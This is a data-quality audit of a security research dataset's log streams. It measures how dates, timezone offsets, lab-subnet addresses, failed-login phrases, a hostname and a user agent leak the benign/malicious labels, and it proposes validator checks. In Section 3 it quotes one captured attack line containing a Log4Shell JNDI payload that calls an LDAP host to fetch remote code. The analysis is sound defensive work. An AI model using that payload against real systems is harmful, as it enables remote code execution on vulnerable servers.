# Raw-Text Label Cues in the Log Channels: Capture Time, Lab Addresses, and Failed Logins

Date: 2026-11-19. Scope: the log sources (`auth_log`, `syslog`, `journal`, `web_access`, `web_error`) of `exp_30d_heavy_v4.db` and `exp_7d_brute_v4.db`, read-only from the local copies in `~/repos/research/security-gym/data/` on `lappy`. The kernel sources are out of scope (their address cue is defect 6). `exp_90d_v4.db` and `exp_365d_realistic_v4.db` were not scanned; the mechanism in Section 2 is a property of the composer and is expected to hold in every composed stream, but their counts are not measured. Every count below is a census of the stream, not a sample, so no sampling statistic applies; each separation reported as perfect is exact on the scanned stream.

Prompted by an external report from a course project trained on the 30-day stream, which found the lab-subnet and year cues and the absent benign failed logins. Every figure in that report was reproduced exactly (Section 3); this audit adds the month and timezone cues and the journal counts.

## 1. Summary

1. The composer rewrites the `timestamp` column but never the time written inside `raw_line`. Benign lines therefore carry the capture time of the personal servers (2012 to 2013 web logs, December 2025 authentication logs, May 2025 syslog), and attack lines carry the capture time of the campaigns (1 and 6 March 2026). Across all log sources of both streams, zero lines have an in-line date equal to the column date.
2. Four surface tokens separate the classes perfectly within a source in the 30-day stream: the BSD header month in `auth_log` (`Dec` against `Mar`) and `syslog` (`May` against `Mar`), and the year and timezone offset in `web_access` (2012 or 2013 with `-0500` against 2026 with `+0000`).
3. The campaigns ran from the lab subnet `192.168.2.0/24`. A `192.168.2.` address appears in 0 of 497,808 benign log lines and in 22,615 of 37,640 malicious log lines (60.08%); excluding `journal`, in 10,682 of 11,181 (95.54%).
4. The benign `auth_log` contains no failed login, because `MaliciousFilter` removed failed-authentication lines when the benign corpus was built (`scripts/build_benign.py`). In the 30-day stream 6,060 of 6,424 malicious `auth_log` lines (94.33%) and 0 of 3,614 benign lines carry a failed-login marker. Unlike items 1 to 3, this cue is semantic: masking it removes the signal a detector is supposed to use, so it is not repairable by text normalization.
5. Neither the separability gate as specified (CORPUS-R-130 tests presence of a source, field, line format, or process name) nor any check in `scripts/validate_labels.py` reads token content inside a line, so none of these cues would be caught by the current or the specified validation.

## 2. Mechanism

`_cycle_source` (`src/security_gym/data/composer.py:284-294`) re-times benign events by assigning `new_event["timestamp"]` and copies the rest of the event unchanged. `_rewrite_attack_timestamps` (`:528-548`) does the same for attack events. Neither touches `raw_line`, so the observation text keeps the original capture time while the column, which drives replay order, carries the composed time. Benign data were captured on personal servers between 2012 and February 2026 in a `-0500` timezone; attack data were captured on Isildur on 2026-03-01 and 2026-03-06 with nginx logging in UTC. The capture-time difference is therefore class-aligned by construction.

The address cue has a separate cause. The benign corpus was scrubbed so that the server identity reads `isildur` / `192.168.2.201` (`build_benign.py` scrub configuration), but benign client addresses are the real public addresses of the personal servers' visitors. The campaign attackers were aliased into `192.168.2.0/24` (`campaigns/*.yaml`, `subnet: "192.168.2.0/24"`), so every attacker address shares the server's private prefix, and no benign client does. The target address `192.168.2.201` itself appears in no log line of either class in the scanned streams; every match is an attacker address.

## 3. Counts, 30-day stream

| Source | Class | Lines | Lab address | Failed-login marker | In-line date token |
|---|---|---:|---:|---:|---|
| `auth_log` | benign | 3,614 | 0 | 0 | `Dec` (3,614) |
| `auth_log` | malicious | 6,424 | 6,181 | 6,060 | `Mar` (6,424) |
| `syslog` | benign | 325 | 0 | 0 | `May` (325) |
| `syslog` | malicious | 256 | 0 | 0 | `Mar` (256) |
| `web_access` | benign | 493,735 | 0 | 0 | 2012 (39,954), 2013 (453,781); `-0500` (493,735) |
| `web_access` | malicious | 4,501 | 4,501 | 0 | 2026 (4,501); `+0000` (4,501) |
| `web_error` | benign | 134 | 0 | 0 | January 2024 (Apache error format) |
| `journal` | malicious | 26,459 | 11,933 | 4,994 | journald JSON export (no header date) |

Totals: benign log lines 497,808 (3,614 + 325 + 493,735 + 134). Malicious log lines 37,640 including `journal` and 11,181 excluding it. The external report's 11,181 matches the exclusion of `journal`, which the environment routes to the `syslog` channel (`envs/log_stream_env.py:123`); `journal` is malicious-only and is already disclosed as defect 8.

Failed-login markers matched `Failed password`, `Invalid user`, `invalid user`, `authentication failure`, `Connection closed by ... [preauth]`, and `maximum authentication attempts`. Malicious `auth_log` breakdown: `Failed password` 3,027, `Invalid user` 2,501, `Connection closed by authenticating user ... [preauth]` 532. The 243 malicious `auth_log` lines without a lab address are post-authentication PAM session lines, which carry no address.

Attacker addresses by last octet: `auth_log` and `journal` use `.101` to `.108` and `.131` to `.132` (SSH campaigns); `web_access` uses `.111` to `.115` (Log4Shell).

Example (malicious `web_access`, column `2012-12-30T12:24:35.061141-05:00`):

```
192.168.2.114 - - [01/Mar/2026:22:22:37 +0000] "GET / HTTP/1.1" 400 102 "${jndi:ldap://192.168.2.114:1389/exploit}" "python-requests/2.32.5"
```

## 4. Counts, 7-day stream

| Source | Class | Lines | Lab address | Failed-login marker | In-line date token |
|---|---|---:|---:|---:|---|
| `auth_log` | benign | 403 | 0 | 0 | `Dec` (403) |
| `auth_log` | malicious | 401 | 401 | 401 | `Mar` (401) |
| `syslog` | benign | 325 | 0 | 0 | `May` (325) |
| `web_access` | benign | 114,335 | 0 | 0 | 2012 (39,954), 2013 (74,381) |
| `web_error` | benign | 23 | 0 | 0 | January 2024 |
| `journal` | malicious | 696 | 696 | 290 | journald JSON export |

The 7-day stream holds no malicious `syslog` or `web_access` line. Every malicious `auth_log` line carries both a lab address and a failed-login marker.

## 5. Method

Two read-only scripts scanned every non-kernel row (`source NOT LIKE 'ebpf%'`, via `idx_events_source`) and tallied by `(source, is_malicious)`: the regex `\b192\.168\.2\.(\d{1,3})\b` on `raw_line`; the Common Log Format year `\[\d{2}/\w{3}/(\d{4}):`; the BSD header `^(\w{3})\s+(\d{1,2}) (\d{2}:\d{2}:\d{2})`, compared by month and day against `timestamp[5:10]`; and the failed-login alternation in Section 3. The timezone offset was read with `substr(raw_line, instr(raw_line,'] ')-5, 5)` grouped by class. Run time was under 30 seconds per stream.

## 6. Implications

1. Any learner that reads `raw_line` can separate the classes in `auth_log`, `syslog`, and `web_access` from a date token alone, independently of the attack content. This is the same defect class as defects 1, 6, and 8 (a surface feature present in one class only), reached through the log channels, which were previously described as unaffected by defects 1 to 6.
2. The log-only results recorded to date (session F1 0.979) were not designed to read these tokens: the keyword baseline uses semantic regexes and rlsecd's features are per-address authentication statistics (`BENIGN_COMPOSITION_AUDIT_20261108.md` Section 5). Those statistics do rest on failed-login counts, however, and the benign corpus contains no failed login, so the log-only detection problem is easier than a deployment would be by construction. Whether any reported result reads the date, timezone, or address tokens directly has not been tested.
3. The date, timezone, and address cues are repairable for consumers by normalization (remove in-line timestamps, replace addresses and numbers with placeholders), as the external report did. The failed-login cue is not repairable in the legacy corpus; it requires a benign baseline whose authentication log retains ordinary failed logins (D3).
4. A composer fix that rewrites the in-line time to agree with the column is mechanical for the BSD, Common Log Format, Apache error, and RFC 3339 formats, but it changes no conclusion unless v4.1 is recomposed (D12 sub-item). Address normalization in the corpus itself would alter the attack content (the Log4Shell payload embeds the attacker address) and is better left to the corrected capture (CORPUS-R-043, D3).

## 7. Recommended checks for the validator

Extend the separability gate from presence to content: for each source and class, tabulate the in-line date tokens (year, month, timezone offset) and the address prefixes (`/16` and `/24`) and fail when a token value occurs in one class only above a minimum count. Run it on the legacy streams first, where it must fail on the cues in Section 3 (CORPUS-R-132).

## 8. Limitations

- `exp_90d_v4.db` and `exp_365d_realistic_v4.db` were not scanned.
- `journal` lines carry their time in journald fields (`__REALTIME_TIMESTAMP`), which were not parsed; `journal` is malicious-only, so the comparison is moot for it.
- The failed-login alternation is a fixed regex list; benign lines matching an unlisted failure phrasing would not be counted. The benign `auth_log` was filtered with the same family of patterns, so an unlisted phrasing is the remaining gap.

## 9. Addendum (2026-12-08): residual cues after masking, all four streams

A second external report, from the ECE 5831 term project (leakage-audit notebook, `leak_counts` in cell 5 and the Longer Streams cell 24; disclosed on slides 6 and 14 of its presentation), masked the in-line timestamps and source addresses of Section 3 and measured three cues that remain after masking. The project left the second and third unmasked by design. Each figure below was reproduced exactly with `LIKE` substring counts over `raw_line`, by `(source, is_malicious)`, on the local copies; the 90-day and 365-day streams are scanned here for the first time, which partly closes the first limitation in Section 8.

| Cue | Source | Stream | Malicious with cue | Benign with cue |
|---|---|---|---|---|
| `Failed password` | `auth_log` | 30d | 3,027 / 6,424 | 0 / 3,614 |
| | | 90d | 3,311 / 6,718 | 0 / 3,858 |
| | | 365d | 11,516 / 23,397 | 0 / 16,025 |
| hostname `isildur` | `syslog` | 30d | 256 / 256 | 0 / 325 |
| | | 90d | 85 / 85 | 0 / 325 |
| | | 365d | 309 / 309 | 11,492 / 13,924 |
| `python-requests` user agent | `web_access` | 30d | 3,645 / 4,501 | 0 / 493,735 |
| | | 90d | 4,828 / 5,949 | 0 / 1,446,244 |
| | | 365d | not yet reproduced (external figure 9,471 / 11,672) | not yet reproduced (external figure 19) |

1. The `Failed password` phrase is a narrower match than the failed-login alternation of Section 3 (3,027 against 6,060 malicious lines on the 30-day stream); the benign count is zero under both. This is the cue of Section 1, item 4, now measured on all four streams.
2. The hostname cue has a cause not previously recorded. In the 30-day and 90-day streams the 325 benign `syslog` lines (267 distinct) are a Debian installer log, not a running server's syslog: the leading programs are `in-target` (104), `debootstrap` (98), `main-menu` (24), `finish-install` (20), `base-installer` (13), `os-prober` (12), and `grub-installer` (10). The installer log format has no hostname field, so the cue is a format difference between classes, not a scrubbing failure. In the 365-day stream the benign `syslog` comes predominantly from scrubbed server logs that carry `isildur` (11,492 of 13,924), and the cue is weak there. The benign `syslog` channel of the two shorter streams therefore holds no ordinary server activity at all, a realism defect in its own right.
3. The `python-requests` user agent is the default of the `requests` library used by the `log4shell` attack module (`attacks/modules/log4shell.py`, the only attack module that imports `requests`). The malicious lines without it are probably requests in which the module placed the JNDI payload in the `User-Agent` header (`injection_headers`, `:41`); this was not inspected. No benign visitor sends it in the 30-day or 90-day streams; this is a tooling cue of the same kind as the lab subnet: a real attacker may send it, but its exclusive presence in one class is a property of the capture, not of the attack.
